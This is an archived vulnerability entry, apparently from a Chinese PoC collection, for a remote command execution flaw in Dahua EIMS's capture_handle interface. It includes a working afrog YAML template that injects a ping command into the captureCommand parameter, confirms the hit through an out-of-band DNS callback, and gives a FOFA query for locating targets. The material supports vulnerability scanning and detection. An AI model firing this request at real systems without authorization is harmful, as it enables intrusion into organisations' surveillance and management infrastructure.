---
title: 'dahua-eims-capture-handle-rce: Dahua EIMS capture_handle Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: dahua eims capture handle
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-eims-capture-handle-rce.yaml
biupoc_url: https://poc.biu.life/ti/HYULIXO6vqRPOm7wORNL_LPH34tpom6CPFce-pmGWkapE0G_3od5mWwhUsBsBM10C9jDOO13X7aRTpdGKRHBHu50i6oBlI3e00SUS-7SYmAMMR-VkA7XDJ6WIQo
references:
- https://nvd.nist.gov/vuln/detail/CVE-2024-13985
- https://www.vulncheck.com/advisories/dahua-eims-rce
- https://github.com/advisories/GHSA-gqv2-wjhw-h44w
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/dahua/dahua-eims-capture-handle-rce.yaml
- https://s4e.io/tools/dahua-eims-remote-code-execution
- https://pentest-tools.com/vulnerabilities-exploits/dahua-eims-remote-command-execution_23961
- https://cn-sec.com/archives/2554372.html
- https://github.com/wy876/POC/blob/main/%E5%A4%A7%E5%8D%8EEIMS-capture_handle%E6%8E%A5%E5%8F%A3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cvefeed.io/vuln/detail/CVE-2024-13985
- https://cve.imfht.com/detail/CVE-2024-13985?lang=en
---

# dahua-eims-capture-handle-rce: Dahua EIMS capture_handle Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HYULIXO6vqRPOm7wORNL_LPH34tpom6CPFce-pmGWkapE0G_3od5mWwhUsBsBM10C9jDOO13X7aRTpdGKRHBHu50i6oBlI3e00SUS-7SYmAMMR-VkA7XDJ6WIQo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dahua eims capture handle
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dahua EIMS capture_handle interface allows remote command execution.fofa: app="dahua-EIMS"

## PoC

```yaml
id: dahua-eims-capture-handle-rce

info:
  name: Dahua EIMS capture_handle Remote Command Execution
  author: Co5mos
  severity: critical
  verified: true
  description: |-
    Dahua EIMS capture_handle interface allows remote command execution.
    fofa: app="dahua-EIMS"
  reference:
    - https://cn-sec.com/archives/2554372.html
  tags: dahua,rce
  created: 2024/03/14

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /config/asst/system_setPassWordValidate.action/capture_handle.action?captureFlag=true&captureCommand=ping%20{{oobDNS}}%20index.pcap
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-eims-capture-handle-rce-dahua-eims-capture-handle-remote-command-execution.yaml`](../../pocs/2025/2025_dahua-eims-capture-handle-rce-dahua-eims-capture-handle-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-eims-capture-handle-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-13985
- https://www.vulncheck.com/advisories/dahua-eims-rce
- https://github.com/advisories/GHSA-gqv2-wjhw-h44w
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/dahua/dahua-eims-capture-handle-rce.yaml
- https://s4e.io/tools/dahua-eims-remote-code-execution
- https://pentest-tools.com/vulnerabilities-exploits/dahua-eims-remote-command-execution_23961
- https://cn-sec.com/archives/2554372.html
- https://github.com/wy876/POC/blob/main/%E5%A4%A7%E5%8D%8EEIMS-capture_handle%E6%8E%A5%E5%8F%A3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cvefeed.io/vuln/detail/CVE-2024-13985
- https://cve.imfht.com/detail/CVE-2024-13985?lang=en
